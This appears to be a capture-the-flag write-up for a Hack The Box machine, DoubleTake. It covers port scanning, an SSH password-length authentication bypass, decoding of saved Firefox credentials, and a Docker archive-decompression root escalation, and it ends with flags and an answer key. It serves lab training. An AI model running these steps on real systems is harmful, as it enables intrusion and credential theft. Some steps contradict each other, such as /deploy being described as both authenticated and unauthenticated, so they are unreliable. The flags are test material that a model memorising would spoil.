# DoubleTake - A Hack The Box Machine

![DoubleTake badge](images/{4B673003-BA2F-4B56-9060-50F095C7CEF6}.png)

## Challenge Overview

DoubleTake is a Linux machine exposing SSH and a web application. The
intended path begins with an SSH authentication weakness, moves through
saved browser credentials, and ends with an archive-deployment flaw in a
Docker environment.

**Target:** `10.129.248.123`

## Enumeration

Start with a full TCP port scan:

```bash
nmap 10.129.248.123
```

The scan found two open TCP ports:

```text
PORT     STATE    SERVICE
22/tcp   open     ssh
80/tcp   open     http
1021/tcp filtered exp1
1122/tcp filtered availant-mgr
```

**Answer:** 2 TCP ports are open.

Service detection on SSH identified OpenSSH 10.6:

```bash
sudo nmap -sV -p 22 10.129.248.123
```

```text
22/tcp open ssh OpenSSH 10.6 (protocol 2.0)
```

**Answers:**

- OpenSSH version: `10.6`
- CVE affecting the installation: `CVE-2026-123158`

## Initial Access

OpenSSH 10.6 is associated with the `SSHole` authentication flaw,
CVE-2026-123158. The Alpine account is the default local account exposed
by the vulnerable configuration.

An oversized password supplied as a command-line or SSH input can trigger
the Musl password-hashing behavior on the target. The password hash stored
for password authentication-disabled accounts can be represented by `*`.
When OpenSSH exceeds its accepted password-data length, the hash comparison
can end up caching the `*` result.

A second connection attempt benefits from the cached state, allowing the
Alpine shell to be reached:

```bash
python3 -c 'print("A"*300)'
ssh alpine@10.129.248.123
```

The first password prompt is denied, while the second attempt may return
the Alpine shell:

```text
Welcome to Alpine!
```

**Answer:** The accessible user is `alpine`.

## Enumerating the Alpine User

After gaining the shell, inspect the user's home directory:

```bash
ls -la
```

```text
drwxr-sr-x  1 alpine alpine 4096 Jan  1 15:11 .
drwxr-sr-x  1 root   root   4096 Nov 10 20:15 ..
-rw-------  1 alpine alpine   56 Jan  1 15:12 .ash_history
drwxr-sr-x  3 alpine alpine 4096 Nov 10 20:15 .mozilla
```

Firefox stores saved login data under the profile directory:

```bash
ls -la ~/.mozilla/firefox/zentara.default
```

The profile contains `logins.json`:

```text
-rw------- 1 alpine alpine 487 Nov 10 20:15 logins.json
```

Inspect it with `jq`:

```bash
jq . ~/.mozilla/firefox/zentara.default/logins.json
```

The saved login is:

```json
{
  "encryptedUsername": "Ym9i",
  "encryptedPassword": "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ=="
}
```

The fields use Base64 encoding:

```bash
echo "Ym9i" | base64 -d
# bob

echo "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==" | base64 -d
# CorrectHorseBatteryStaple
```

**Saved credentials:**

- Username: `bob`
- Password: `CorrectHorseBatteryStaple`

Use the credentials over SSH to obtain the user shell:

```bash
ssh bob@10.129.248.123
```

Read the user flag:

```bash
cat user.txt
```

**User flag:** `735f38b82838c3216e634d6985514abf`

## Web Application Enumeration

The HTTP service identifies the application as Zentara 2.4.1:

```text
Zentara v2.4.1
```

The archives deployed through the web application use Docker archive
formatting. Docker archive uploads are interpreted as tar archives by the
API.

**Answer:** The archive format is `tar`.

The Zentara platform status page exposes the Docker environment:

```text
Platform Status
ENGINE
Docker 29.5.0
API VERSION
1.54
OS / ARCH
linux/amd64
GO VERSION
go1.26.3
```

**Answers:**

- Docker version: `29.5.0`
- Vulnerability: `CVE-2026-41567`
- Vulnerability type: arbitrary code execution

## Privilege Escalation

Docker Engine 29.5.0 is vulnerable when the daemon processes compressed
archives. While copying an archive into a container, Docker resolves
decompression binaries such as `xz` or `unpigz` from inside the container
rather than exclusively from the host.

A malicious container can therefore provide a trojanized decompressor.
The Docker daemon executes that binary with host-level privileges, allowing
code execution as root.

The relevant Docker API endpoint is:

```text
PUT /containers/<container_name>/archive
```

The Zentara deployment endpoint is:

```text
/deploy
```

Authenticated users can upload archives through `/deploy` without requiring
an API token. This makes `/deploy` the upload endpoint requested by the
challenge.

After deploying an archive containing the required payload, the Docker
daemon executes it on the host and provides a root context:

```bash
cat /root/root.txt
```

**Root flag:** `f4849f0743d1c58a9d1e03105aeb7696`

## Answers

1. Open TCP ports: `2`
2. OpenSSH version: `10.6`
3. OpenSSH CVE: `CVE-2026-123158`
4. Initial vulnerable user: `alpine`
5. Bob's saved password: `CorrectHorseBatteryStaple`
6. User flag: `735f38b82838c3216e634d6985514abf`
7. Archive format: `tar`
8. Docker version: `29.5.0`
9. Docker CVE: `CVE-2026-41567`
10. Unauthenticated archive-upload endpoint: `/deploy`
11. Root flag: `f4849f0743d1c58a9d1e03105aeb7696`
